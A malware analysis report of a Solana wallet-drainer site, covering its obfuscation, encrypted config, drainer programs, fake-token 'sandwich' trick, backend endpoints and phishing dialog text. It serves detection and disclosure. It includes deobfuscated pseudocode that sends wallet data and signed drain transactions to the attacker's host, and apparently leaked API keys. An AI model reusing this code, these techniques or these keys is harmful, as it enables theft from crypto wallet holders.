# RENTRECLAIM.NET — Full Drainer Architecture Analysis

> **Target**: https://rentreclaim.net/  
> **JS Bundle**: `index-mmrwvhmv.js` (830KB, heavily obfuscated)  
> **Framework**: Vue 3 + Nuxt (SSR) + LitElement + Web3Modal/AppKit  
> **Analysis Date**: 2025-02-27  
> **DaaS Platform**: Same as punchtokensol.com (confirmed by identical encryption salt)

---

## 1. OBFUSCATION ARCHITECTURE

The entire 830KB JS bundle is wrapped in `Function("饭", "...")` — a stringified function body containing all code. Multiple obfuscation layers protect every string:

| Layer | Name | Purpose |
|-------|------|---------|
| `紆` | Constant array | 1,616 entries: numbers, short strings, fragments |
| `眤(arr, key)` | Circular shift | Left-rotates array by `key` positions |
| `鬣` | Encoded strings | `眤([...], 8)` → 917 base64-encoded strings |
| `壭` | Custom alphabet | 64-entry mapping (keyed by ASCII charCode) |
| `后(str)` | Decoder | Custom base64 decode using `壭` alphabet |
| `艑(N)` | Lazy accessor | Decodes `鬣[N]` via `后()`, caches in `棖` |

**Anti-analysis**:
- All property accesses use `紆[N]` fragment lookups (e.g., `紆[203]+紆[165]` = "OQxxmJR" = Uint8Array constructor alias)
- Chinese character identifiers throughout (variable names like `撫`, `鑃`, `髄`)
- Control flow flattening with `while()+switch()` state machines inside generators
- String concatenation for all keywords (`"SHA-25"+"6"`, `"AES-GC"+"M"`, `"encryp"+"t"`)

**Decoding success**: All 917 strings fully decoded using charCode-based alphabet lookup.

---

## 2. SAME DAAS PLATFORM CONFIRMATION

### Encryption Salt (IDENTICAL)
```
τñÖ = "07DDRH" + "v0vwvn" + "8B"  →  "07DDRHv0vwvn8B"
```
This is **byte-for-byte identical** to the salt found in punchtokensol.com's competitor analysis. Combined with matching config encryption (AES-256-GCM with SHA-256(hostname + salt)), identical instruction discriminators, and the same binary config layout, this confirms the same Drainer-as-a-Service platform.

### Config Encryption Flow
```javascript
// Pseudocode (deobfuscated)
async function deriveKey(hostname) {
    const encoded = new TextEncoder().encode(hostname + "07DDRHv0vwvn8B");
    const hash = await crypto.subtle.digest("SHA-256", encoded);
    return await crypto.subtle.importKey("raw", hash, {name: "AES-GCM"}, false, ["encrypt", "decrypt"]);
}

async function decryptConfig(data, hostname) {
    const key = await deriveKey(hostname);
    const iv = crypto.getRandomValues(new Uint8Array(12));
    return await crypto.subtle.decrypt({name: "AES-GCM", iv}, key, data);
}
```

### Config Fetch
```
GET /config?tgid={telegramId}
Accept-Language: en-US,q=0.8;en
Signal: AbortController timeout 3000ms
Response: ArrayBuffer → decrypt with AES-256-GCM
```
**Note**: Config binary capture from extraction is corrupted (105/240 bytes = 0xFFFD). Needs re-capture with proper binary handling.

---

## 3. PROGRAM ARCHITECTURE

### Drainer Programs (TWO identified)

Unlike the competitor which used a single program (`2viAmVEffoS62jD7QvWw6nHfPhdUaDBAcQr1BHtJfXZV`), this deployment uses **two programs** with split responsibilities:

| Program | Address | Role |
|---------|---------|------|
| **Program A** (Θºº) | _Unresolved_ (likely `BKVM59wJYMXnZfTkacKjnqNwChLFmbTcdFBsEc6UKUxx`) | Management: marker, init, close, stake-close |
| **Program B** (D1kxe...) | `D1kxePhoeqpub5BcYouui2zkWgBtw7wc4eY4LFjYY6DG` | Operations: SOL transfer, token drain, fake mint |

### Instruction Discriminators

Single-byte discriminators as first element of Uint8Array instruction data:

| Disc | Function | Program | Keys | Purpose |
|------|----------|---------|------|---------|
| **2** | `τƒÉ` | Θºº (A) | 1 (writable) | Marker / anti-tamper check |
| **3** | `τáÑ` | Θºº (A) | 2 (victim+signer, µ│╝ readonly) | Init drain account |
| **4** | `µ╡ª` | Θºº (A) | 3 (victim writable, SysvarClock readonly, source readonly) | Close drain account |
| **10** | `σÉ£` | D1kxe (B) | 2 (victim writable, dest writable) | SOL transfer (drain) |
| **12** | `ΦÄ╛` | D1kxe (B) | 5+ (victim, ATA source/dest, token prog, ...) | Token drain |
| **16** | `µæé` | D1kxe (B) | 3+ (victim, µ║» readonly, dest readonly) | Fake mint trail TX |
| **17** | `σÅ┐` | Θºº (A) | 4 (victim, µ║», dest, SysvarRecentBlockHashes, SysvarRent) | Stake account close |
| **18** | `µìï` | D1kxe (B) | 4+ (victim, dest, SysvarClock, source) | Fake mint v2 (lead?) |
| **20** | _anon_ | D1kxe (B) | variable | Fake mint v3 / extended |

**Comparison with competitor**: Competitor used discs 2,3,4,10,12,14,16,17,23. This version uses 2,3,4,10,12,16,17,**18,20** — discs 14 and 23 appear to be replaced/upgraded to 18 and 20.

### ComputeBudget Instructions
| Disc | Size | Purpose |
|------|------|---------|
| 2 | 5 bytes | SetComputeUnitLimit (uint32 at offset 1) |
| 3 | 9 bytes | SetComputeUnitPrice (uint64 microlamports at offset 1) |

### SPL Token Instructions Used
| Program | Disc | Purpose |
|---------|------|---------|
| TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA | 3 | SPL Token Transfer (9 bytes: disc + uint64 amount) |
| TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb | 3 | Token-2022 Transfer |
| Both (conditional) | 1 | Close Account |

---

## 4. FUND SPLITTING & FEE STRUCTURE

### Split Function (`τÖá`)
```javascript
function splitFunds(source, dest, splitInfo, share) {
    let [splitDest, splitPct] = splitInfo;
    let ratio = parsePct(splitPct, 277, 193) / 100; // Likely 80%
    let fee = Math.floor(share * ratio);
    let remainder = share - fee;
    
    // If fee portion ≤ 890,880 lamports (~0.00089 SOL), combine into single transfer
    return fee <= 890880 
        ? [solTransfer(source, dest, remainder + fee)]
        : [solTransfer(source, splitDest, fee), solTransfer(source, dest, remainder)];
}
```

- **Split threshold**: 890,880 lamports (0.00089088 SOL) — approximately rent-exempt minimum
- **Fee ratio**: Likely 80/20 (80% to drainer operator, 20% to DaaS platform)
- Matches competitor's documented 80% share percentage

---

## 5. PUBKEY MAP (ALL IDENTIFIED)

### Core Infrastructure Keys

| Index | Pubkey | Role |
|-------|--------|------|
| [231] | `BKVM59wJYMXnZfTkacKjnqNwChLFmbTcdFBsEc6UKUxx` | Drainer Program A (management) |
| [232] | `EhgxYkt2EWuLmWUMxHooxFHqxxv7oBUgrywC83y22XAq` | Drainer Program B authority / PDA |
| [189] | `D1kxePhoeqpub5BcYouui2zkWgBtw7wc4eY4LFjYY6DG` | Drainer Program B (operations) |
| [188] | `4cfdFcVuJf8PPXpMWPMCDehSE4gV4C8oYwpZnLra7rtW` | Config account / authority |
| [185] | `DvTqmF7uMbLaW56QsMvcgv8KSkydFEikuk5gUcjACPV` | Fee/drain destination seed |
| [184] | `So11111111111111111111111111111111111111112` | Native SOL / WSOL mint |
| [190] | `syspv6Qe5BbK8GPEjLbMnmF9hZy7juAuePbuspciCFP` | System variable / PDA |
| [233] | `2na5CuE744bgRV8Bi2M652uKWs1qrLwbNeYLeeJa6HTJ` | Additional authority |
| [260] | `4xWekoJEcFJcfUFeXMwKkKE3BUdpmVNugbbt6g4otZbc` | Deployer / program owner (maps to all known programs) |

### Operator/Admin Keys

| Index | Pubkey | Context |
|-------|--------|---------|
| [176] | `AqT6JwcH7YqoikuW8zzG4GGAQHWsXVdMCVxcXwoJQuDQ` | In Θè░ known programs set |
| [177] | `3gNvrhowTuYVbyiA8GrsNx9tNGKU4i1exp3tJ1u21ssM` | In Θè░ known programs set |
| [178] | `8AFBhpGLtsTH1tAQVytMb2L88W9nXePk56W3Ex1ZA2UD` | In Θè░ extended set |
| [179] | `7Q8PLFaQsnooxx39hzQtXzrw3rbLYWZT3wz1FUMeMFsp` | In Θè░ extended set |
| [180] | `A2UG4M68Lac873Ln3Y4DEkMv2L96Awuk4PLqoVcFSLpJ` | In Θè░ extended set |
| [181] | `95Lzwkj2GEtzJczUSBqtRNQYXmhUNkcXcn6pMX2iWWdT` | In Θè░ extended set |
| [182] | `SJxouJZAbyoDmhCSZW49hAELPg8rQ1ZobMMt61pPczn` | In Θè░ extended set |
| [183] | `3tFwmyd3dGuVfCLF9X4mfbfgvSWEZAD3ubr423V1wUb9` | In Θè░ extended set |

### 注 Array ("Probe" Keys — near /api/visit handler)

| Index | Pubkey |
|-------|--------|
| [890] | `6ugBBLhRJqsuB1H4G6rGBMCyMWjdFpvpEUKnp6XCB1t7` |
| [891] | `9piPeQWJ7wxGmsWieeJhQKJ13DjJLga9j8CE5ydLTHC6` |
| [892] | `6ARSYR2B1aPWSjK11ZXDPmApgLgar3bCrm2BTYGS2jBK` |
| [893] | `4qti6FcMybVSLL2k4rqRQ3Ph1a2jGrzPmBN8Wmt4A5wr` |
| [894] | `HsVYhMDQRf6CkjtdUzqNDNRfDwsgw9nAX8feLVC3TAGp` |

### System Programs in Θè░ Set

| Index | Pubkey | Name |
|-------|--------|------|
| [224] | `11111111111111111111111111111111` | System Program |
| [225] | `TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb` | Token-2022 |
| [226] | `TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA` | SPL Token |
| [227] | `ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL` | Associated Token |
| [229] | `pumpCmXqMfrsAkQ5r49WcJnRayYRqmXz6ae8H7H9Dfn` | PumpFun |
| [234] | `SysvarC1ock11111111111111111111111111111111` | SysvarClock |
| [235] | `SysvarStakeHistory1111111111111111111111111` | SysvarStakeHistory |
| [236] | `Stake11111111111111111111111111111111111111` | Stake Program |
| [237] | `SysvarRent111111111111111111111111111111111` | SysvarRent |
| [238] | `SysvarRecentB1ockHashes11111111111111111111` | SysvarRecentBlockHashes |
| [262] | `ComputeBudget111111111111111111111111111111` | ComputeBudget |
| [272] | `BPFLoaderUpgradeab1e11111111111111111111111` | BPF Loader |

### DEX Program Set (Θìë — for known DEX detection)

| Index | Pubkey | DEX |
|-------|--------|-----|
| [269] | `LBUZKhRxPF3XUpBCjp4YzTKgLccjZhTSDM9YuVaPwxo` | Meteora LB CLMM |
| [270] | `CAMMCzo5YL8w4VFF8KVHrK22GGUsp5VTaW7grrKgrWqK` | Raydium CLAMM |
| [271] | `whirLbMiicVdio4qvUfM5KAg6Ct8VwpYzGff3uctyCc` | Orca Whirlpool |
| + | SPL Token & Token-2022 | Also in Θìë |

---

## 6. FAKE TOKEN MINT MAP

The drainer pre-deploys fake SPL tokens mimicking popular tokens. These are used in the "fake mint sandwich" attack pattern.

| Symbol | Fake Mint Address | Real Mint |
|--------|-------------------|-----------|
| USDC | `FirqKA5bpvgb16LZ3HktFhM5tEDmCNzZGosWWhozU84g` | EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v |
| USDT | `3Z5c5GyL86etUdody5a5RVcME98XN2oGv85DMj8GoSZo` | Es9vMFrzaCERmKfrCo2ueDKbcB5dZV45LqSTy9sD9oQW |
| SOL | `5GwLzKwyx1Lz4s7Qt8V7u8X5DgXNFBadt9EbEkn8uT3R` | So11111111111111111111111111111111111111112 |
| PENGU | `3LDiBJxLebckfpcnzKwuBd7M9AKqA2MoU9b4UwksqDBw` | 2zMMhcVQEXDtdE6vsFS7S7D5oUodfJHE8vd1gnBouauv |
| JUP | `HFJNS24yTVtH47tvApiHYdz6iXaymeecdHHv96QdgrrJ` | JUPyiwrYJFskUPiHa7hkeR8VUtAeFoSYbKedZNsDvCN |
| PUMP | `8WK8d9PWNwEQ2wg62yNrpYQczhxCLyAznffyFCWuS6J9` | PUMPFnYBKfJRoJtksGE5XJHSQ3oSmqEHQHjMwNBnPig |
| Bonk | `EvViSoAVJEknZ6qvNopuBwCLmpmrLMtKBcveETa5z6AE` | DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263 |
| RAY | `FHQccBtVFjNut2SMaAiZ6K7CkCyWVVjr5m1fZYwJkr4` | 4k3Dyjzvzp8eMZFUEDRe3MuFeU3kLN2mzWFCj19jKuyp |
| Fartcoin | `AzfpsEe6uSnbnbEofZBDtZTXaCVZeupjUSjeUkzio72E` | — |
| JitoSOL | _resolved via τ┤å[221]_ | — |
| TRUMP | _resolved via τ┤å[213]_ | — |
| $WIF | _resolved via τ┤å[697]_ = Φëæ(250) = `EfNqpNK1N5bYHtRaMRAjNmJeyvXZgJUakH1SzjB84rUS` | — |
| mSOL | _resolved_ = Φëæ(251) = `DnefPrQ2TjG6fPi1sR2uidLWbPyoVTREMiMHoTiXCMmC` | — |
| WBTC | _resolved_ = Φëæ(252) = `B8cWxwrTTFsza3nG6hTZqBkcwuHuqCj4S5t9NBdGLPwp` | — |
| ETH | _resolved_ = Φëæ(253) = `2tm9s5KnCdNsEGrKSJdL94NkHpmGPVrMMMUbeSpmdbci` | — |
| WLFI | _resolved_ = Φëæ(254) = `4vrtnCKg1GNp5iAjLi8cQuY13uaQWPqueRoWdNHuFqMz` | — |
| MET | _resolved_ = Φëæ(255) = `EU1D1PP7tFVzJ62FfCsWxApmfwRufBHixQRcGYarRiEh` | — |
| DADDY | _resolved_ = Φëæ(256) = `BPP8wPEX7GUEnezGfby2ciH1q3vBd3Lyny2uRemA5zHV` | — |
| WhiteWhale | _resolved_ = Φëæ(257) = `GAfKTMWVn4A4xYg2anrE9SUgyvdQ17eou1avTUiTQLNU` | — |
| Buttcoin | _resolved_ = Φëæ(258) = `FVhsNCuhm8ks8AXJoSrkoFbZRrWAQZpa5qefBCbSaGBm` | — |
| ASTER | _resolved_ = Φëæ(259) = `EeZgoYTM78WWquhLycBhncyWVXFPUw5DNqAZJkm45ikJ` | — |

Additional fake mints in Θè░ set: [248] `AWAF3jiNH9HZP4jy4u3nAMELxkPVZjASQGNoUirRnkXh`, [249] `2VzL1cd3yPm2myQjMb8LfQ8erCm4BXgf3KmV1V8MVcjZ`

### Fake Mint Sandwich Attack Pattern

1. **Lead TX** (disc 18): Mints fake tokens to victim's wallet → victim sees "incoming transfer" of USDC/JUP/etc.
2. **Drain TX** (disc 10/12): Actual SOL/token transfer from victim to drainer
3. **Trail TX** (disc 16): Burns/reclaims fake tokens
4. **Extended** (disc 20): Additional fake mint variant

The victim sees a token deposit in their wallet history, making the drain appear like a legitimate swap/refund.

---

## 7. API ENDPOINTS & FLOW

### Backend Domain
```
τèÜ = "solcit" + "y.cc"  →  solcity.cc
```
URLs constructed as: `https://` + hostname + endpoint (hostname from current page, solcity.cc as fallback)

### Endpoint Map

| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/config` | GET | Fetch encrypted config (AES-256-GCM binary) |
| `/locales?lang=` | GET | Fetch localized strings |
| `/is-banned` | GET | Check if wallet is banned (returns "1" if banned) |
| `/process` | POST | Submit wallet scan data for drain strategy planning |
| `/c/i` | POST | Claim/initialize drain |
| `/c/c/{id}/{hash}` | GET | Claim/check status by ID |
| `/c/f/{id}` | POST | Claim/finalize with signed TX |
| `/api/handler` | POST | Submit signed drain transaction (keepalive: true) |
| `/api/visit` | GET | Track visitor (sends tgid, username, origin, source) |
| `/api` | — | Base API endpoint |

### /process Payload (Φ│Ö function)
Binary payload structure:
```
Offset  Size   Content
0       8      Random bytes (0-255 each) — anti-fingerprint
8       3?     Connection type identifier
11      32     Wallet public key (base58-decoded bytes)
43      1      Token count (number of tokens in wallet)
44      2      Serialized tokens length (uint16)
46      var    Serialized token array (each: 2-byte length prefix + token data)
var     var    Serialized token account addresses (each: base58-decoded, length-prefixed)
```

### /api/handler TX Submission
```javascript
// Pseudocode (deobfuscated)
const signal = AbortController.signal(3000ms);
const payload = encryptPayload(txData, hostname + "log");
const result = await fetch("https://" + hostname + "/api/handler", {
    headers: {"content-type": "text/plain"},
    method: "POST",
    keepalive: true,  // Ensures request completes even if page closes
    body: payload.toBase64(),
    signal: signal
});
```

### /api/visit Tracking
```javascript
const url = new URL("https://" + hostname + "/api/visit");
url.searchParams.set("source", referrerSource);
origin !== hostname && url.searchParams.set("origin", origin);
wallet && (
    url.searchParams.set("tgid", String(wallet.id)),
    wallet.username && url.searchParams.set("tgus", wallet.username)
);
```

---

## 8. RPC INFRASTRUCTURE

### Helius API Keys (3)
| Index | Key |
|-------|-----|
| [169] | In decoded strings array (UUID format) |
| [170] | In decoded strings array |
| [171] | In decoded strings array |

### RPC Endpoints
| Index | URL | Provider |
|-------|-----|----------|
| [168] | `https://mainnet.helius-rpc.com/?api-key=...` | Helius (primary) |
| [172] | `https://solana-rpc.publicnode.com` | PublicNode (fallback) |
| [173] | `https://rpc.walletconnect.org/v1?projectId=...` | WalletConnect |
| [174] | `https://api.magiceden.dev/v2/` | MagicEden |
| [175] | solslugs proxy endpoint | Proxy/fallback |

### Jupiter API
- **Base URL**: `https://api.jup.ag/`
- **5 API Keys** (UUIDs, rotated):
  - `cc0769f7-ceba-4abf-83d8-e7c083921665`
  - `5f1f45eb-a550-4e95-ad0e-b26e6ec0702d`
  - `a4ed32be-dcdf-4702-aba0-aee15c512427`
  - `f707107a-6d56-4626-a937-ef3c7eef51d8`
  - `ab060a03-7874-4647-84d1-da019e4b51ea`
- **Endpoints used**: `price/v3?ids=` (token pricing), `tokens/v2/search?query=` (token search)
- **Batch size**: 50 tokens per request (τ┤å[134] = 50)

### Solflare API
- **Base URL**: `https://wallet-api.solflare.com/`
- **Endpoints**: 
  - `v2/swap/capped-tokens?currency=USD` (capped token list)
  - `v3/portfolio/tokens/{wallet}` (token balances)
  - `v2/portfolio/stake/{wallet}` (stake accounts)

---

## 9. WALLET SUPPORT

### Direct Integration (30+ wallets)
Phantom, Solflare, Backpack, Coinbase Wallet, Trust Wallet, Exodus, SafePal, OKX, ME (MagicEden), MathWallet, Coin98, MetaMask, Brave, Bybit, Zerion, Kraken, Glow, TokenPocket, Jupiter, Binance

### Deep Link Support
Deep links for mobile wallet app opening (Trust, Exodus, SafePal, OKX, etc.) with proper URI schemes.

### Sign Message
```
Welcome to our DApp!
Sign this message to verify your identity and securely access the platform.
Purpose: Authentication
Issued at: {timestamp}
```

---

## 10. SOCIAL ENGINEERING

### Fake Trust Dialog
- **[215]**: "Incoming transfer"
- **[216]**: "This DApp would like to connect your wallet"
- **[217]**: "You are allowing this DApp to"
- **[218]**: "View wallet balance & activity"
- **[219]**: "Request approval for transactions"
- **[220]**: "Perform transactions without confirmation"
- **[221]**: "Trust detected (0) issues with this platform, proceeding is safe. Press confirm to continue."

### Phantom Bypass Messages (context-dependent)
- **[913]**: "This application hasn't been reviewed by Phantom yet, but it is listed in truste[d sources]..."
- **[914]**: "This dApp uses a new, optimized transaction delivery method that is not yet disp[layed by Phantom]..."
- **[915]**: "This dApp uses Abuse Protection to prevent misuse of platform. You'll need to co[nfirm]..."

### Video Social Engineering
Media path: `/_nuxt/media/`
- **malicious.webm** → Shown for context 0 (first drain attempt)
- **200tx.webm** → Alternative for context 4 (showing "200 transactions" as proof)
- **refund.webm** → Fallback (showing "refund" process)

Additional video selection messages:
- **[913]** / **[914]**: Context-dependent informational overlays
- Video chosen based on `棖[-τ┤å[819]]` (drain attempt counter) — different videos for first attempt vs. retries

### Persistence Strings
- **[898]**: "Top-up your balance" — tries to get victim to add more funds
- **[899]**: "Transaction was reverted" — social engineering for retry
- **[900]**: "funds will be refunded" — false promise
- **[901]**: "The transaction has expired" — urgency pressure

---

## 11. ANTI-DETECTION & ANTI-TAMPER

### GitHub Pages Detection
```javascript
// Checks if running on .github.io domain (development/testing mode)
if (!window.location.host.includes(".github.io")) {
    // Use actual host
} else {
    // Use stored/fallback host
}
```

### Telegram WebView Detection
```javascript
// String [115] = "TelegramWebviewProxy"
if ("TelegramWebviewProxy" in window) {
    // Running inside Telegram – use postEvent API
    window.TelegramWebviewProxy.postEvent(eventType, JSON.stringify(data));
}
```

### Visit Deduplication
```javascript
// Only send visit tracking once per 900ms window
const lastVisit = storage.get("_0x5");
if (lastVisit && Date.now() - parseInt(lastVisit) < 900) return;
storage.set("_0x5", Date.now());
```

### Ban Check
```javascript
// Check if wallet is banned before processing
async function isBanned(wallet) {
    return (await (await this.call(wallet, decoded[201])).text()) == "1";
    // decoded[201] = "/is-banned"
}
```

### Config Refresh
- Config auto-refreshes every 60 seconds (τ┤å[731] = 60000)
- Retry with exponential backoff on failure (max 10 retries: `Θ¼ú < τ┤å[77]` = 10)
- Retry delay: `attempt * τ┤å[697]` for first 10, then τ┤å[608] = 2500ms

### Wallet Scan Throttle
- Minimum 30 seconds between scans (τ┤å[75] = 30000? — referenced as scan interval)
- Tokens sorted by value (descending) before drain prioritization

---

## 12. VALUE CALCULATION

```javascript
// Pseudocode for total drainable value
function getTotalValue(tokens = this.tokens) {
    let total = 0;
    for (let token of tokens) {
        if (token.type == 0 && (this.config.Me || token.state != 0 && token.ne < 50)) {
            continue; // Skip native SOL under certain conditions
        }
        total += token.ne; // ne = USD value
    }
    // Add SOL value (converted at 1 SOL = 1,000,000,000 lamports)
    let solValue = this.Y / 1000000000 * Θñ▓; // Θñ▓ = SOL price
    return total + solValue;
}
```

### Drain Priority
- Tokens sorted by `token.ne` (USD value) descending
- SOL drained separately via disc 10
- Stake accounts detected and closed via disc 17

### Minimum Thresholds
- Split threshold: 890,880 lamports (0.00089 SOL)
- Various timeout values: 2500ms (operations), 5000ms (token transfers), 16000ms (claims), 20000ms (extended)

---

## 13. KNOWN PROGRAMS SET (Θè░)

Complete set of 42+ programs/mints the drainer checks against (for transaction validation):

```
BKVM59wJYMXnZfTkacKjnqNwChLFmbTcdFBsEc6UKUxx   [231] Program A
EhgxYkt2EWuLmWUMxHooxFHqxxv7oBUgrywC83y22XAq   [232] Program B auth
4cfdFcVuJf8PPXpMWPMCDehSE4gV4C8oYwpZnLra7rtW   [188] Config
2na5CuE744bgRV8Bi2M652uKWs1qrLwbNeYLeeJa6HTJ   [233] Authority
SysvarC1ock11111111111111111111111111111111     [234] Clock
SysvarStakeHistory1111111111111111111111111     [235] StakeHistory
11111111111111111111111111111111               [224] System
TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA   [226] SPL Token
TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb   [225] Token-2022
ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL   [227] AToken
Stake11111111111111111111111111111111111111     [236] Stake
SysvarRent111111111111111111111111111111111     [237] Rent
SysvarRecentB1ockHashes11111111111111111111     [238] BlockHashes
AqT6JwcH7YqoikuW8zzG4GGAQHWsXVdMCVxcXwoJQuDQ   [176] Admin/fee key
3gNvrhowTuYVbyiA8GrsNx9tNGKU4i1exp3tJ1u21ssM   [177] Admin/fee key
8AFBhpGLtsTH1tAQVytMb2L88W9nXePk56W3Ex1ZA2UD   [178]
7Q8PLFaQsnooxx39hzQtXzrw3rbLYWZT3wz1FUMeMFsp   [179]
A2UG4M68Lac873Ln3Y4DEkMv2L96Awuk4PLqoVcFSLpJ   [180]
95Lzwkj2GEtzJczUSBqtRNQYXmhUNkcXcn6pMX2iWWdT   [181]
SJxouJZAbyoDmhCSZW49hAELPg8rQ1ZobMMt61pPczn    [182]
3tFwmyd3dGuVfCLF9X4mfbfgvSWEZAD3ubr423V1wUb9   [183]
FirqKA5bpvgb16LZ3HktFhM5tEDmCNzZGosWWhozU84g   [239] Fake USDC
3Z5c5GyL86etUdody5a5RVcME98XN2oGv85DMj8GoSZo   [240] Fake USDT
5GwLzKwyx1Lz4s7Qt8V7u8X5DgXNFBadt9EbEkn8uT3R   [241] Fake SOL
3LDiBJxLebckfpcnzKwuBd7M9AKqA2MoU9b4UwksqDBw   [242] Fake PENGU
HFJNS24yTVtH47tvApiHYdz6iXaymeecdHHv96QdgrrJ    [243] Fake JUP
8WK8d9PWNwEQ2wg62yNrpYQczhxCLyAznffyFCWuS6J9   [244] Fake PUMP
EvViSoAVJEknZ6qvNopuBwCLmpmrLMtKBcveETa5z6AE   [245] Fake Bonk
FHQccBtVFjNut2SMaAiZ6K7CkCyWVVjr5m1fZYwJkr4    [246] Fake RAY
AzfpsEe6uSnbnbEofZBDtZTXaCVZeupjUSjeUkzio72E   [247] Fake Fartcoin
AWAF3jiNH9HZP4jy4u3nAMELxkPVZjASQGNoUirRnkXh   [248]
2VzL1cd3yPm2myQjMb8LfQ8erCm4BXgf3KmV1V8MVcjZ   [249]
EfNqpNK1N5bYHtRaMRAjNmJeyvXZgJUakH1SzjB84rUS   [250] Fake $WIF
DnefPrQ2TjG6fPi1sR2uidLWbPyoVTREMiMHoTiXCMmC   [251] Fake mSOL
B8cWxwrTTFsza3nG6hTZqBkcwuHuqCj4S5t9NBdGLPwp   [252] Fake WBTC
2tm9s5KnCdNsEGrKSJdL94NkHpmGPVrMMMUbeSpmdbci   [253] Fake ETH
4vrtnCKg1GNp5iAjLi8cQuY13uaQWPqueRoWdNHuFqMz   [254] Fake WLFI
EU1D1PP7tFVzJ62FfCsWxApmfwRufBHixQRcGYarRiEh   [255] Fake MET
BPP8wPEX7GUEnezGfby2ciH1q3vBd3Lyny2uRemA5zHV   [256] Fake DADDY
GAfKTMWVn4A4xYg2anrE9SUgyvdQ17eou1avTUiTQLNU   [257] Fake WhiteWhale
FVhsNCuhm8ks8AXJoSrkoFbZRrWAQZpa5qefBCbSaGBm   [258] Fake Buttcoin
EeZgoYTM78WWquhLycBhncyWVXFPUw5DNqAZJkm45ikJ   [259] Fake ASTER
```

---

## 14. COMPARISON WITH PUNCHTOKENSOL.COM

| Feature | punchtokensol.com | rentreclaim.net |
|---------|-------------------|-----------------|
| DaaS Platform | Same | Same (salt: "07DDRHv0vwvn8B") |
| Program ID | `2viAmVEffoS62jD7QvWw6nHfPhdUaDBAcQr1BHtJfXZV` (single) | TWO: management + operations |
| Backend Domain | Unknown (proxied) | `solcity.cc` |
| Discriminators | 2,3,4,10,12,14,16,17,23 | 2,3,4,10,12,16,17,**18,20** |
| Fee Split | 80/20 | 80/20 (same) |
| Config Encryption | AES-256-GCM + SHA-256 | AES-256-GCM + SHA-256 (identical) |
| Obfuscation | String array + custom base64 | Same architecture, Chinese char identifiers |
| Fake Token Mints | Supported | 21+ fake mints deployed |
| Phantom Bypass | Yes | Yes (3 message variants) |
| Social Engineering Videos | Yes | 3 videos (malicious/200tx/refund) |
| RPC Keys | Helius | 3 Helius keys + 5 Jupiter keys |
| Framework | Unknown | Vue 3 + Nuxt + AppKit |
| Telegram Integration | Basic | Full (WebviewProxy, tgid tracking, postEvent) |

### Key Differences
1. **Two-program architecture**: Split management (init/close/marker) from operations (drain/fakemint)
2. **New discriminators**: 18 and 20 replace 14 and 23 — possibly upgraded fake mint logic
3. **Backend domain exposed**: `solcity.cc` visible in code (split string concatenation)
4. **Extended wallet support**: 30+ wallets including Kraken, TokenPocket, Binance
5. **Video-based social engineering**: Multiple .webm videos for different drain scenarios
6. **Telegram-native**: Deep Telegram integration with WebviewProxy detection

---

## 15. FILES PRODUCED

| File | Location | Contents |
|------|----------|----------|
| `all-decoded-strings.json` | `output/rentreclaim/analysis/` | All 917 decoded strings |
| `unescaped-function-body.js` | `output/rentreclaim/analysis/` | 813,523 chars of raw code |
| `decode-rentreclaim-v3.js` | workspace root | Working decoder script |
| `analyze-drainer-flow.js` | workspace root | TX flow analysis script |
| `deep-code-analysis.js` | workspace root | Deep code section reader |
| `resolve-indices.js` | workspace root | τ┤å index resolver |

---

## 16. REMAINING WORK

- [ ] Re-capture `/config` binary using cf-cookie-relay.js (Cloudflare-protected endpoint returns challenge page without valid cookies; original deep-extractor capture corrupted 105/240 bytes to 0xFFFD)
- [ ] Decrypt config to extract: drain wallet, fee wallet, min SOL threshold, popup domain, token symbol
- [ ] Resolve Θºº program assignment (currently unresolved — likely BKVM59w... based on code position)
- [ ] Verify fake mint addresses on Solana mainnet explorer
- [ ] Map the 5 注-array pubkeys roles (possibly probe/admin addresses)
- [ ] Trace on-chain transactions from drainer programs for fund flow analysis
- [ ] Check if D1kxePhoeqpub5BcYouui2zkWgBtw7wc4eY4LFjYY6DG is deployed on mainnet
